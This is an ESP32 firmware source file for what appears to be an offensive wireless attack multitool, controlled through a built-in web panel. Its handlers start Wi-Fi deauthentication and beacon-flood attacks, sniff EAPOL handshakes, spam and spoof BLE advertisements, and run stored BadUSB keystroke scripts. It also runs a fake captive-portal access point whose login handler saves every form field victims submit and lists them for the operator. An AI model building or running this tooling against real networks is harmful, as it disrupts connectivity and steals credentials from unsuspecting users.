#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <LittleFS.h>
#include <esp_system.h>
#include <vector>

#include "config.h"
#include "ui.h"
#include "logutil.h"
#include "wifi_tools.h"
#include "ble_tools.h"
#include "portal.h"
#include "usb_tools.h"
#include "ir_tools.h"

WebServer server(80);

static bool      g_haveOp = false;
static IPAddress g_opIp;

// 门户开启后：带 Cookie 的请求（本机操作台）照常进 UI，其余一律进认证页
static bool isOperator() {
  if (!Portal::active()) return true;
  if (server.hasArg("k") && server.arg("k") == AP_PASS) return true;   // 救命通道
  String ck = server.header("Cookie");
  if (ck.indexOf("s3op=1") >= 0) return true;
  if (g_haveOp && server.client().remoteIP() == g_opIp) return true;
  return false;
}

static String okJson() { return "{\"ok\":true}"; }
static String errJson(const char* m) { return String("{\"ok\":false,\"err\":\"") + m + "\"}"; }

// ---------------------------------------------------------------- 页面
static void handleRoot() {
  if (server.hasArg("k") && server.arg("k") == AP_PASS) {   // ?k=热点密码 可直接夺回控制台
    g_haveOp = true;
    g_opIp = server.client().remoteIP();
  }
  if (isOperator()) {
    server.sendHeader("Set-Cookie", "s3op=1; Path=/; Max-Age=604800");
    server.send_P(200, "text/html", INDEX_HTML);
  } else {
    server.sendHeader("Cache-Control", "no-store");
    server.send(200, "text/html", Portal::page());
  }
}

static void servePortal() {
  server.sendHeader("Cache-Control", "no-store");
  server.send(200, "text/html", Portal::page());
}

static void handleNotFound() {
  String uri = server.uri();

  // 各平台连通性探测（iOS / Android / Windows）→ 直接给认证页，触发"登录网络"弹窗
  if (!isOperator()) {
    servePortal();
    return;
  }
  if (uri == "/generate_204" || uri == "/hotspot-detect.html" ||
      uri == "/connecttest.txt" || uri == "/ncsi.txt") {
    server.send(204, "text/plain", "");
    return;
  }
  server.send(404, "application/json", errJson("not found"));
}

// ---------------------------------------------------------------- 状态
static void handleStatus() {
  String s = "{";
  s += "\"fw\":\"" FW_NAME "\",\"ver\":\"" FW_VERSION "\",";
  s += "\"ip\":\"" + WiFi.softAPIP().toString() + "\",";
  s += "\"ap\":\"" + jsonEscape(WiFi.softAPSSID()) + "\",";
  s += "\"up\":" + String(millis() / 1000) + ",";
  s += "\"heap\":" + String((uint32_t)ESP.getFreeHeap()) + ",";
  s += "\"cli\":" + String(WiFi.softAPgetStationNum()) + ",";
  s += "\"portal\":" + String(Portal::active() ? 1 : 0) + ",";

  s += "\"deauth\":{\"run\":" + String(WifiTools::deauthRunning() ? 1 : 0) +
       ",\"sent\":" + String(WifiTools::deauthSent()) + "},";
  s += "\"beacon\":{\"run\":" + String(WifiTools::beaconRunning() ? 1 : 0) +
       ",\"sent\":" + String(WifiTools::beaconSent()) + "},";
  s += "\"sniff\":{\"run\":" + String(WifiTools::sniffRunning() ? 1 : 0) +
       ",\"ch\":" + String(WiFi.channel()) +
       ",\"pkt\":" + String(WifiTools::sniffPackets()) +
       ",\"eapol\":" + String(WifiTools::sniffEapol()) +
       ",\"file\":\"" + jsonEscape(WifiTools::sniffFile()) + "\"},";
  s += "\"ble\":{\"scan\":" + String(BleTools::scanRunning() ? 1 : 0) +
       ",\"spam\":" + String(BleTools::spamRunning() ? 1 : 0) +
       ",\"sent\":" + String(BleTools::spamSent()) +
       ",\"rate\":" + String(BleTools::spamRate()) +
       ",\"dev\":" + String(BleTools::deviceCount()) + "}";
  s += "}";
  server.send(200, "application/json", s);
}

// ---------------------------------------------------------------- Wi-Fi 扫描
static void handleScanStart() {
  WifiTools::scanStart();
  server.send(200, "application/json", okJson());
}

static void handleScanResult() {
  String s = "{\"state\":" + String(WifiTools::scanState()) + ",\"aps\":[";
  const auto& v = WifiTools::scanResults();
  for (size_t i = 0; i < v.size(); i++) {
    if (i) s += ",";
    s += "{\"ssid\":\"" + jsonEscape(v[i].ssid) + "\",\"bssid\":\"" + v[i].bssid + "\",";
    s += "\"rssi\":" + String(v[i].rssi) + ",\"ch\":" + String(v[i].channel) +
         ",\"enc\":" + String(v[i].enc) + "}";
  }
  s += "]}";
  server.send(200, "application/json", s);
}

// ---------------------------------------------------------------- Deauth
static void handleDeauth() {
  String bssid = server.arg("bssid");
  uint8_t ch   = (uint8_t)server.arg("ch").toInt();
  String tgt   = server.arg("target");
  uint32_t cnt = (uint32_t)server.arg("count").toInt();
  uint16_t dly = (uint16_t)server.arg("delay").toInt();
  if (!dly) dly = 20;

  bool ok = WifiTools::deauthStart(bssid, ch, tgt, cnt, dly);
  logAdd(String("Deauth ") + bssid + " ch" + String(ch) + (ok ? " 启动" : " 失败"));
  server.send(200, "application/json", ok ? okJson() : errJson("bssid/channel"));
}

static void handleDeauthStop() {
  WifiTools::deauthStop();
  server.send(200, "application/json", okJson());
}

// ---------------------------------------------------------------- Beacon
static void handleBeacon() {
  String raw = server.arg("ssids");
  uint16_t dly = (uint16_t)server.arg("delay").toInt();

  std::vector<String> list;
  int start = 0;
  for (int i = 0; i <= (int)raw.length(); i++) {
    if (i == (int)raw.length() || raw[i] == '\n' || raw[i] == '|' || raw[i] == ',') {
      String t = raw.substring(start, i);
      t.trim();
      if (t.length()) { if (t.length() > 32) t = t.substring(0, 32); list.push_back(t); }
      start = i + 1;
    }
  }
  bool ok = WifiTools::beaconStart(list, dly ? dly : 5);
  logAdd("Beacon 洪水 " + String((int)list.size()) + " 个 SSID " + (ok ? "启动" : "失败"));
  server.send(200, "application/json", ok ? okJson() : errJson("ssids"));
}

static void handleBeaconStop() {
  WifiTools::beaconStop();
  server.send(200, "application/json", okJson());
}

// ---------------------------------------------------------------- 抓包
static void handleSniffStart() {
  uint8_t ch = (uint8_t)server.arg("ch").toInt();
  bool ok = WifiTools::sniffStart(ch ? ch : 1);
  server.send(200, "application/json", ok ? okJson() : errJson("open"));
}

static void handleSniffStop() {
  WifiTools::sniffStop();
  server.send(200, "application/json", okJson());
}

// ---------------------------------------------------------------- BLE
static void handleBleScanStart() {
  uint32_t sec = (uint32_t)server.arg("sec").toInt();
  BleTools::scanStart(sec);
  server.send(200, "application/json", okJson());
}

static void handleBleScanStop() {
  BleTools::scanStop();
  server.send(200, "application/json", okJson());
}

static void handleBleList() {
  String s = "{\"scan\":" + String(BleTools::scanRunning() ? 1 : 0) + ",\"dev\":";
  s += BleTools::devicesJson();
  s += "}";
  server.send(200, "application/json", s);
}

static void handleBleSpamStart() {
  String set = server.arg("set");
  uint16_t adv = (uint16_t)server.arg("adv").toInt();
  uint16_t gap = (uint16_t)server.arg("gap").toInt();
  if (!gap) gap = (uint16_t)server.arg("delay").toInt();   // 兼容旧参数
  BleTools::spamStart(set, adv, gap);
  server.send(200, "application/json", okJson());
}

static void handleBleSpamStop() {
  BleTools::spamStop();
  server.send(200, "application/json", okJson());
}

// 学包：把扫描到的第 i 台设备的原始广播存成模板并连发
static void handleBleLearn() {
  int idx = server.arg("i").toInt();
  uint16_t adv = (uint16_t)server.arg("adv").toInt();
  uint16_t gap = (uint16_t)server.arg("gap").toInt();
  if (!gap) gap = (uint16_t)server.arg("delay").toInt();
  bool ok = BleTools::spamLearn(idx, adv, gap);
  server.send(200, "application/json", ok ? okJson() : errJson("index/adv"));
}

static void handleBleAdvStart() {
  String n = server.arg("name");
  if (!n.length()) n = "AirPods Pro";
  BleTools::advStart(n);
  server.send(200, "application/json", okJson());
}

static void handleBleAdvStop() {
  BleTools::advStop();
  server.send(200, "application/json", okJson());
}

// ---------------------------------------------------------------- 门户
static void handlePortalStart() {
  String ssid = server.arg("ssid");
  if (!ssid.length()) ssid = AP_SSID;
  g_opIp = server.client().remoteIP();
  g_haveOp = true;
  bool ok = Portal::start(ssid, AP_PASS);
  server.send(200, "application/json", ok ? okJson() : errJson("ap"));
}

static void handlePortalStop() {
  Portal::stop();
  server.send(200, "application/json", okJson());
}

static void handlePortalCreds() {
  String s = "{\"list\":" + Portal::credsJson() + "}";
  server.send(200, "application/json", s);
}

static void handlePortalCredsClear() {
  Portal::clearCreds();
  server.send(200, "application/json", okJson());
}

static void handleLogin() {
  String data;
  for (int i = 0; i < server.args(); i++) {
    if (data.length()) data += "&";
    data += server.argName(i) + "=" + server.arg(i);
  }
  Portal::addCred(Portal::currentSsid(), data, server.client().remoteIP());
  server.send(200, "text/html", Portal::successPage());
}

// ---------------------------------------------------------------- 文件
static void handleFsList() {
  File root = LittleFS.open("/");
  if (!root) { server.send(200, "application/json", "{\"files\":[]}"); return; }
  File f = root.openNextFile();
  String s = "{\"files\":[";
  bool first = true;
  while (f) {
    if (!f.isDirectory()) {
      if (!first) s += ",";
      first = false;
      String n = String(f.name());
      if (n.startsWith("/")) n = n.substring(1);
      s += "{\"n\":\"" + jsonEscape(n) + "\",\"sz\":" + String((uint32_t)f.size()) + "}";
    }
    f = root.openNextFile();
  }
  s += "]}";
  root.close();
  server.send(200, "application/json", s);
}

static void handleFsGet() {
  String p = server.arg("f");
  if (!p.startsWith("/")) p = "/" + p;
  if (!LittleFS.exists(p)) { server.send(404, "text/plain", "not found"); return; }
  File f = LittleFS.open(p, "r");
  if (!f) { server.send(500, "text/plain", "open failed"); return; }
  String name = p.substring(p.lastIndexOf('/') + 1);
  server.sendHeader("Content-Disposition", "attachment; filename=" + name);
  server.streamFile(f, "application/octet-stream");
  f.close();
}

static void handleFsRm() {
  String p = server.arg("f");
  if (!p.startsWith("/")) p = "/" + p;
  bool ok = LittleFS.remove(p);
  server.send(200, "application/json", ok ? okJson() : errJson("rm"));
}

static void handleFsClean() {
  File root = LittleFS.open("/");
  File f = root.openNextFile();
  std::vector<String> del;
  while (f) {
    String n = String(f.name());
    if (!n.startsWith("/")) n = "/" + n;
    if (n.endsWith(".pcap")) del.push_back(n);
    f = root.openNextFile();
  }
  root.close();
  for (auto& n : del) LittleFS.remove(n);
  server.send(200, "application/json", okJson());
}

// ---------------------------------------------------------------- BadUSB
static void handleBadusbList() {
  String arr;
  UsbTools::listJson(arr);
  server.send(200, "application/json", "{\"files\":" + arr + "}");
}

static void handleBadusbSave() {
  String name = server.arg("name");
  String body = server.arg("body");
  bool ok = name.length() && UsbTools::save(name, body);
  server.send(200, "application/json", ok ? okJson() : errJson("name/fs"));
}

static void handleBadusbRun() {
  String name = server.arg("name");
  bool ok = UsbTools::run(name);
  server.send(200, "application/json", ok ? okJson() : errJson("run"));
}

static void handleBadusbStop() {
  UsbTools::stop();
  server.send(200, "application/json", okJson());
}

// ---------------------------------------------------------------- 红外
static void handleIrPresets() {
  String s = "[";
  for (int i = 0; i < IrTools::presetCount(); i++) {
    if (i) s += ",";
    s += "\"" + jsonEscape(String(IrTools::presetName(i))) + "\"";
  }
  s += "]";
  server.send(200, "application/json", "{\"list\":" + s + "}");
}

static void handleIrPreset() {
  int n = server.arg("n").toInt();
  bool ok = IrTools::sendPreset(n);
  server.send(200, "application/json", ok ? okJson() : errJson("n"));
}

static void handleIrNec() {
  uint8_t addr = (uint8_t)strtol(server.arg("addr").c_str(), nullptr, 0);
  uint8_t cmd  = (uint8_t)strtol(server.arg("cmd").c_str(), nullptr, 0);
  uint8_t rep  = (uint8_t)server.arg("rep").toInt();
  if (!rep) rep = 2;
  IrTools::sendNec(addr, cmd, rep);
  server.send(200, "application/json", okJson());
}

// ---------------------------------------------------------------- 其它
static void handleLog() {
  server.send(200, "application/json", "{\"log\":\"" + jsonEscape(logDump()) + "\"}");
}

static void handleReboot() {
  server.send(200, "application/json", okJson());
  delay(300);
  ESP.restart();
}

// ---------------------------------------------------------------- setup
void setup() {
  Serial.begin(115200);
  delay(200);
  Serial.printf("\n\n=== %s %s ===\n", FW_NAME, FW_VERSION);

  if (!LittleFS.begin(true)) {
    Serial.println("LittleFS 挂载失败（分区表可能没有 spiffs 分区）");
  }

  BleTools::begin();                                       // 先起 BLE，减少内存碎片
  WifiTools::begin(AP_SSID, AP_PASS, AP_CHANNEL);          // 再起 AP
  IrTools::begin();                                        // 红外发射（GPIO4）
  UsbTools::begin();                                       // BadUSB（按需初始化）

  server.on("/", HTTP_GET, handleRoot);
  server.on("/login", HTTP_POST, handleLogin);
  server.on("/login", HTTP_GET, handleRoot);

  server.on("/api/status", HTTP_GET, handleStatus);
  server.on("/api/scan/start", HTTP_GET, handleScanStart);
  server.on("/api/scan/result", HTTP_GET, handleScanResult);
  server.on("/api/deauth", HTTP_GET, handleDeauth);
  server.on("/api/deauth/stop", HTTP_GET, handleDeauthStop);
  server.on("/api/beacon", HTTP_GET, handleBeacon);
  server.on("/api/beacon/stop", HTTP_GET, handleBeaconStop);
  server.on("/api/sniff/start", HTTP_GET, handleSniffStart);
  server.on("/api/sniff/stop", HTTP_GET, handleSniffStop);

  server.on("/api/ble/scan/start", HTTP_GET, handleBleScanStart);
  server.on("/api/ble/scan/stop", HTTP_GET, handleBleScanStop);
  server.on("/api/ble/list", HTTP_GET, handleBleList);
  server.on("/api/ble/spam/start", HTTP_GET, handleBleSpamStart);
  server.on("/api/ble/spam/stop", HTTP_GET, handleBleSpamStop);
  server.on("/api/ble/spam/learn", HTTP_GET, handleBleLearn);
  server.on("/api/ble/adv/start", HTTP_GET, handleBleAdvStart);
  server.on("/api/ble/adv/stop", HTTP_GET, handleBleAdvStop);

  server.on("/api/portal/start", HTTP_GET, handlePortalStart);
  server.on("/api/portal/stop", HTTP_GET, handlePortalStop);
  server.on("/api/portal/creds", HTTP_GET, handlePortalCreds);
  server.on("/api/portal/creds/clear", HTTP_GET, handlePortalCredsClear);

  server.on("/api/fs/list", HTTP_GET, handleFsList);
  server.on("/api/fs/get", HTTP_GET, handleFsGet);
  server.on("/api/fs/rm", HTTP_GET, handleFsRm);
  server.on("/api/fs/clean", HTTP_GET, handleFsClean);

  server.on("/api/log", HTTP_GET, handleLog);
  server.on("/api/reboot", HTTP_GET, handleReboot);

  server.on("/api/badusb/list", HTTP_GET, handleBadusbList);
  server.on("/api/badusb/save", HTTP_POST, handleBadusbSave);
  server.on("/api/badusb/save", HTTP_GET, handleBadusbSave);
  server.on("/api/badusb/run", HTTP_GET, handleBadusbRun);
  server.on("/api/badusb/stop", HTTP_GET, handleBadusbStop);
  server.on("/api/ir/presets", HTTP_GET, handleIrPresets);
  server.on("/api/ir/preset", HTTP_GET, handleIrPreset);
  server.on("/api/ir/nec", HTTP_GET, handleIrNec);

  server.onNotFound(handleNotFound);
  server.begin();

  logAdd("系统就绪 http://" + WiFi.softAPIP().toString());
  Serial.printf("AP: %s  PASS: %s\n打开 http://%s\n", AP_SSID, AP_PASS,
                WiFi.softAPIP().toString().c_str());
}

void loop() {
  server.handleClient();
  Portal::loop();
  WifiTools::loop();
  BleTools::loop();
  delay(1);
}
